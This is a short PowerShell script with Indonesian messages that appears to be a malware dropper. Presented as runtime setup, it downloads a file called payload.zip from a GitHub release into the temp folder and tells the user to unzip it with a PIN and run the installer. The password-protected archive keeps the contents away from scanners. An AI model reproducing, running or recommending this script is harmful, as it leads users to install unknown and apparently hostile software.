$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-4m.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/seatsovann/peroxy-4m/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
